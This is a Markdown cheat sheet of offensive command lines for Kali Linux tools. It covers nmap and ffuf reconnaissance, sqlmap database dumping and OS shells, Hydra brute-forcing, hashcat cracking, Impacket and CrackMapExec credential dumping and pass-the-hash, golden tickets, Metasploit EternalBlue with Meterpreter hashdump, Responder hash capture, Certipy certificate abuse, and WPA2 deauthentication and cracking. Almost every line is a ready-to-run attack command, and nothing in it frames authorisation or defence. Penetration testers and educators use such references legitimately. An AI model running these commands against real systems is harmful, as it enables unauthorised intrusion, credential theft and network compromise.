# Kali Tool Command Reference

## Nmap
```bash
nmap -sn 10.0.0.0/24                         # ping sweep
nmap -sCV -T4 -p- target -oA scan            # full scan + scripts + version
nmap -sU --top-ports 200 target              # UDP top 200
nmap --script smb-vuln-ms17-010 target       # specific script
nmap -A target                               # aggressive (OS + version + scripts + traceroute)
nmap --script=http-enum,http-title -p80,443 target  # web enum
nmap -sV --version-intensity 9 target        # deep version detection
nmap --open -oG - 10.0.0.0/24 | grep "Up"   # grep live hosts
# Parse results
grep "open" scan.gnmap | awk -F'/' '{print $1}' | sort -u
```

## ffuf
```bash
# Directory scan
ffuf -u https://target/FUZZ -w wordlist.txt -mc 200,301,302,401,403 -fc 404

# Extension scan
ffuf -u https://target/FUZZ -w words.txt -e .php,.bak,.txt,.conf -mc 200

# POST body fuzzing
ffuf -u https://target/api -X POST -d '{"user":"FUZZ"}' \
  -H "Content-Type: application/json" -w users.txt

# Vhost discovery
ffuf -u https://target -H "Host: FUZZ.target.com" -w subs.txt -mc 200 -fs DEFAULT_SIZE

# Parameter fuzzing
ffuf -u "https://target/page?FUZZ=test" -w params.txt -mc 200

# Auth bypass
ffuf -u https://target/admin -H "X-Forwarded-For: FUZZ" -w ips.txt -mc 200
```

## sqlmap
```bash
sqlmap -u "https://target?id=1" --dbs --batch
sqlmap -u "https://target?id=1" -D dbname --tables
sqlmap -u "https://target?id=1" -D dbname -T users --dump
sqlmap -r burp-request.txt --level=5 --risk=3 --batch
sqlmap -u "https://target" --data='{"id":"1"}' --dbms=mysql
sqlmap -u "https://target?id=1" --os-shell              # if file write permitted
sqlmap -u "https://target?id=1" --technique=T --time-sec=3  # time-based only
```

## Hydra
```bash
# HTTP POST form
hydra -L users.txt -P passes.txt target http-post-form \
  "/login:user=^USER^&pass=^PASS^:Invalid" -t 30 -V

# SSH
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://target -t 4

# FTP
hydra -L users.txt -P passes.txt ftp://target

# RDP
hydra -l admin -P passes.txt rdp://target

# SMB
hydra -L users.txt -P passes.txt smb://target
```

## Hashcat
```bash
# Hash modes
# 0     = MD5
# 100   = SHA1
# 1000  = NTLM
# 1800  = sha512crypt (Linux shadow)
# 3200  = bcrypt
# 5600  = Net-NTLMv2
# 13100 = Kerberos TGS (Kerberoast)
# 18200 = Kerberos AS-REP
# 22000 = WPA-PBKDF2-PMKID+EAPOL (WPA2)

hashcat -m 1000 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 5600 netntlmv2.txt rockyou.txt
hashcat -m 13100 tgs.txt rockyou.txt --force
hashcat --show -m 1000 ntlm.txt         # show cracked hashes
hashcat -m 1000 -a 3 ntlm.txt ?u?l?l?l?d?d  # mask attack
```

## Impacket Suite
```bash
GetUserSPNs.py domain/user:pass -dc-ip DC    # Kerberoast
GetNPUsers.py domain/ -no-pass -usersfile u.txt  # AS-REP
secretsdump.py domain/admin:pass@target      # dump all hashes
psexec.py domain/admin:pass@target           # shell via SMB exec
wmiexec.py domain/admin:pass@target          # shell via WMI
smbexec.py domain/admin@target -hashes :NTLM # PTH shell
atexec.py domain/admin:pass@target "whoami"  # task exec
ntlmrelayx.py -tf targets.txt -smb2support  # relay captured NTLM
ticketer.py -nthash NTHASH -domain-sid S-1-5-... -domain domain.local user  # golden ticket
```

## CrackMapExec
```bash
crackmapexec smb targets.txt -u user -p pass
crackmapexec smb targets.txt -u user -H NTLM_HASH    # PTH
crackmapexec smb targets.txt -u user -p pass --shares
crackmapexec smb targets.txt -u user -p pass --sam    # dump SAM
crackmapexec smb targets.txt -u user -p pass --lsa    # dump LSA
crackmapexec smb targets.txt -u user -p pass -x "whoami"  # command exec
crackmapexec smb targets.txt -u user -p pass --pass-pol
crackmapexec winrm target -u user -p pass -x "whoami"
crackmapexec ldap DC -u user -p pass --users
crackmapexec ldap DC -u user -p pass --asreproast asrep.txt
crackmapexec ldap DC -u user -p pass --kerberoasting tgs.txt
```

## BloodHound
```bash
# Collection
bloodhound-python -u user -p pass -d domain.local -ns DC_IP --zip -c All

# In BloodHound GUI:
# Queries → "Shortest Path to Domain Admin"
# Queries → "Find Kerberoastable Users"
# Queries → "Computers with Unsupported OS"
# Mark owned nodes after gaining access
```

## Metasploit
```bash
msfconsole -q
# Useful commands inside:
search type:exploit platform:windows cve:2021
use exploit/windows/smb/ms17_010_eternalblue
show options
set RHOSTS 10.0.0.1
set LHOST 10.0.0.1
run

# Meterpreter useful:
getuid; getpid; sysinfo
hashdump
getsystem           # local privesc attempt
run post/multi/recon/local_exploit_suggester
run post/windows/gather/credentials/credential_collector
port forward: portfwd add -l 4444 -r 10.0.0.2 -p 3389
```

## Responder
```bash
responder -I eth0           # passive — capture hashes
responder -I eth0 -rdwv     # verbose with WPAD + DNS + DHCP
# Captured hashes go to /usr/share/responder/logs/
# Crack with: hashcat -m 5600 hashes.txt rockyou.txt
```

## Certipy (ADCS)
```bash
certipy find -u user@domain.local -p pass -dc-ip DC_IP -stdout  # find templates
certipy req -u user@domain.local -p pass -ca 'CA-Name' -template 'VulnTemplate'  # ESC1
certipy auth -pfx user.pfx -domain domain.local -username user -dc-ip DC_IP
```

## Aircrack-ng Suite
```bash
airmon-ng check kill                    # kill interfering processes
airmon-ng start wlan0                   # enable monitor mode
airodump-ng wlan0mon                    # scan networks
airodump-ng -c 6 --bssid AA:BB:CC -w cap wlan0mon  # capture target
aireplay-ng -0 10 -a AA:BB:CC wlan0mon # deauth (force handshake)
aircrack-ng -w rockyou.txt cap-01.cap  # crack WPA2
```
